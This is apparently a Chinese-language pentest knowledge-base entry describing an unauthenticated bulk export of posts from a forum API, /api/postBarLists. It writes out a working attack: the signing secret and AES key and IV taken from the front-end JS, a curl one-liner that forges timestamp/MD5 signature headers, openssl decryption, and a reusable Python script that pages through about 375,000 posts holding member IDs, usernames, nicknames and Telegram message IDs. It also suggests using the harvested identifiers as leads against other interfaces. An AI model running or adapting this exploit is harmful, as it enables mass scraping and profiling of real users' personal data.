# ltap 论坛 /api/postBarLists 未认证全量帖文导出（timestamp+sign 头 + AES 响应信封）

> 归类：info-leak（接口无身份校验 + 前端硬编码签名/AES 常量 ⇒ 业务库级批量导出）
> 同族关系：本族另有两面已入库 —— `/api` 加密请求信封（config/base、config/lists）见 kb#721；静态 JSON 评论源 `/luntan/site_bbs/commentLists-*.js` 见 kb#729。本条是第三种形态：**GET + timestamp/sign 请求头**，请求体不加密、响应加密。
> 影响：匿名拿到全站帖文索引（实测 totalSize=374898、totalPage=18745），含 member_id、用户名、昵称、Telegram 消息 ID、帖文正文、图片路径；可翻页全量导出。

## 0. 一句话原理

网关把「签名」当成认证：只要 `sign = MD5(timestamp + secret)` 对得上就放行，不检查任何账号/Cookie/Token；而 `secret` 与响应解密用的 AES key/IV 前缀都硬编码在前端 JS 里。签名与解密都能离线复刻，签名因此不构成边界。

## 1. 前置条件

- 目标可达：`https://<HOST>/api/postBarLists`（openresty 前置）。
- 目标前端 JS 可匿名下载，从中抠出 `sign` 用的 secret、AES key、IV 前缀。
- 无需账号 / Cookie / Authorization / Referer。
- 本机有系统代理时 curl 加 `--noproxy '*'`（python `trust_env=False`），否则可能被劫持到 CDN 首页。
- 依赖 openssl CLI；时钟必须准（见 §7 的 410 判据）。

## 2. 从目标前端抠常量

```bash
# 落地页 → 主 JS
curl -sS --noproxy '*' https://<HOST>/ | grep -oE 'src="[^"]+\.js"'
# 在 bundle 里找签名与 AES 常量（写法因部署而异，以下为实测形态）
curl -sS --noproxy '*' 'https://<静态域>/<main>.<hash>.js' \
  | grep -oE '(sign|secret|sign_key|this\.key|this\.iv)[^,;]{0,90}'
```

本例实测常量（前端公开协议常量，换部署会变，务必每次重抠）：

```
sign secret  = 1eb877de692dacb39cbce1ce0cd224fd   # 32 字符小写 hex 形态字符串
AES key      = 9a1d65b4a693ad0e40e5b156df25e406   # 32 字符 ASCII，直接当 AES-256 key 字节
AES iv 前缀  = 9a61e6977b                         # 10 字符 ASCII，补响应 suffix(6) 成 16B
mode         = AES-256-CBC
```

要点：key/iv 前缀都是 **ASCII 字符串**，直接 `printf %s ... | xxd -p` 取字节 hex，**不要**当 hex 或 base64 解码。

## 3. 请求与签名

```
TS   = 当前秒级时间戳
SIGN = MD5( str(TS) + secret )      # 小写 hex；timestamp 在前、secret 在后、无分隔符
```

```http
GET /api/postBarLists?page=1&size=20 HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148
timestamp: <TS>
sign: <SIGN>
Accept: */*
```

一键复现：

```bash
TS=$(date +%s)
SIGN=$(printf '%s' "${TS}1eb877de692dacb39cbce1ce0cd224fd" | md5sum | awk '{print $1}')
curl -sS --noproxy '*' -m 25 \
  -A 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148' \
  -H "timestamp: $TS" -H "sign: $SIGN" \
  "https://<HOST>/api/postBarLists?page=1&size=20" -o pb.json \
  -w 'HTTP %{http_code} %{size_download}B ct=%{content_type}\n'
```

期望回显：

```json
{"code":200,"time":"2026-11-12 01:48:03","msg":"success",
 "data":{"suffix":"9d1554","data":"<base64 密文，约 300KB>"}}
```

判据（成立即非预期）：
1. 零 Cookie / 零 Authorization，仅两个自算请求头 → `HTTP 200` + `code:200` + `data.data` 密文；
2. 用前端常量能解出合法 UTF-8 JSON，且 `totalSize/totalPage/list[]` 结构完整；
3. 换 `page` / 调大 `size` 均正常返回 —— 参数由客户端完全控制；
4. 阴性对照：改动 sign 任一字符，或使用过期 timestamp → 服务端返回业务错误码（见 §7），说明确实校验签名、本次成功来自前端密钥泄漏而非服务端不校验。

## 4. 离线解密

```bash
SUF=9d1554      # 响应里的 suffix

python3 - <<'PY' > pb.bin
import base64,json,sys
j=json.load(open('pb.json'))
sys.stdout.buffer.write(base64.b64decode(j['data']['data'].replace('\\/','/')))
PY

openssl enc -d -aes-256-cbc \
  -K $(printf %s '9a1d65b4a693ad0e40e5b156df25e406' | xxd -p) \
  -iv $(printf %s "9a61e6977b${SUF}" | xxd -p) \
  -in pb.bin -out pb.json.plain
```

实测解出（正文截断，成员值按需脱敏）：

```json
{"page":1,"size":20,"totalSize":374898,"totalPage":18745,"members":null,
 "list":[
   {"id":908659,"member_id":1104080,"one_level_id":298,"two_level_id":336,
    "three_level_id":0,"title":"<帖子标题>","content":"<正文 HTML，含 <br/> 分段>",
    "telegram_message_id":<int|null>,
    "member_obj":{"id":"","username":"<用户名>","nickname":"<昵称>"},
    "photo_albums":["/resou***s/uploads/img/....jpg"]}
 ]}
```

价值点：
- `totalSize=374898 / totalPage=18745`：整站帖文索引，等同业务库匿名导出；
- `member_id` + `member_obj.username/nickname` + `telegram_message_id`：可用于成员画像、跨接口关联、对内 TG 渠道定位；
- `content` 原样 HTML、`photo_albums` 为站内图片相对路径 —— 帖子正文与素材一并可拖。

> 导出内容可能含违法/成人内容，落盘时只保留结构字段与计数，正文按需截断，不要整段粘进报告。

## 5. 可复用的分页导出脚本

```python
#!/usr/bin/env python3
# usage: python3 pb_export.py https://<HOST> <secret32> <key32> <iv10> [size] [max_pages]
import sys, json, time, base64, subprocess, urllib.request, hashlib

HOST, SECRET, KEY, IV0 = sys.argv[1].rstrip('/'), sys.argv[2], sys.argv[3], sys.argv[4]
SIZE = int(sys.argv[5]) if len(sys.argv) > 5 else 20
MAXP = int(sys.argv[6]) if len(sys.argv) > 6 else 10
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148"
KEYHEX = KEY.encode().hex()

def dec(b64, suffix):
    iv = (IV0 + suffix).encode().hex()
    p = subprocess.run(["openssl", "enc", "-d", "-aes-256-cbc", "-K", KEYHEX, "-iv", iv],
                       input=base64.b64decode(b64.replace("\\/", "/")), capture_output=True)
    return p.stdout if p.returncode == 0 else None

for page in range(1, MAXP + 1):
    ts = int(time.time())
    sign = hashlib.md5(f"{ts}{SECRET}".encode()).hexdigest()
    url = f"{HOST}/api/postBarLists?page={page}&size={SIZE}"
    req = urllib.request.Request(url, headers={"User-Agent": UA,
                                               "timestamp": str(ts), "sign": sign})
    try:
        with urllib.request.urlopen(req, timeout=40) as r:
            j = json.loads(r.read())
    except Exception as e:
        print(page, "ERR", e); time.sleep(1); continue
    if j.get("code") != 200:
        print(page, "BIZ-ERR", j.get("code"), j.get("message")); break
    d = j["data"]
    plain = dec(d["data"], d["suffix"][:6])
    if plain is None:
        print(page, "DECFAIL", d.get("suffix")); continue
    o = json.loads(plain)
    print(page, "total", o.get("totalSize"), "page_items", len(o.get("list") or []))
    with open(f"pb_{page}.json", "wb") as f:
        f.write(plain)
    time.sleep(1.2)          # 只读限速
```

判据：`total` 稳定为 374898（或该部署的固定值）、`page_items` 等于 size（末尾页除外），逐页 JSON 可解。

## 6. 同签名面的其它匿名接口（实测）

| 接口 | 匿名结果 |
|---|---|
| `GET /api/postBarLists?page=N&size=M` | 200，全站帖文索引，可翻页 |
| `GET /api/trendingLists` | 200，309227B 密文，热门列表同样匿名可取 |

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `{"code":410,"message":"请求失效",...}` | timestamp 过期。服务端有新鲜度窗口（实测一年前的 timestamp 直接 410，秒级当前时间可用）→ 用 `date +%s` 现算，并确保本机时钟准 |
| `{"code":...,"message":"签名错误"}` 类 | sign 算错：拼接顺序应为 `timestamp+secret`、无分隔符、小写 MD5；secret 必须取自当前部署前端（换站会变） |
| 解密 `bad decrypt` / pad block corrupted | key/IV 被误当 hex 或 base64 解码；key 是 32 字符 ASCII、IV = 10 字符 ASCII 前缀 + 响应 `suffix` 前 6 字符，整串 ASCII 转 hex |
| base64 解出来是乱码但能解 | `suffix` 取错（取响应体 `data.suffix`，不是请求时间戳） |
| 密文里出现 `\/` | 先 `replace("\\/","/")` 再 base64 解码 |
| 返回站点首页 / HTML | 本机系统代理劫持 → `--noproxy '*'` / `trust_env=False` |
| 200 但 `code` 非 200 | 路径拼错（`/api/postBarLists`，参数走 query `page/size`），或签名头缺失 |

## 8. 边界与接力

1. 本条是**只读导出**面：未发现写接口可利用（同族写面在 kb#729 已证否，POST 落到静态 `.js` 路径被 openresty 403）。
2. 拿到 `member_id / username / telegram_message_id` 后可作横向线索：同族 `/api` 需登录接口（kb#721 中 `code 2000` 类）仍属边界，别把本条当认证绕过。
3. 目标若为同族多部署，**密钥/secret 会换**：每站重新从前端抠，不要硬套本条常量。
4. 只读、限速（≥1s/请求），`size` 不要一次拉太大，避免把生产源站打崩。
5. 常量均来自目标前端公开 JS（协议常量，非用户凭据），保留原文便于复用；主机名以 `<HOST>` 表示，成员用户名/昵称/Telegram ID 不落库。
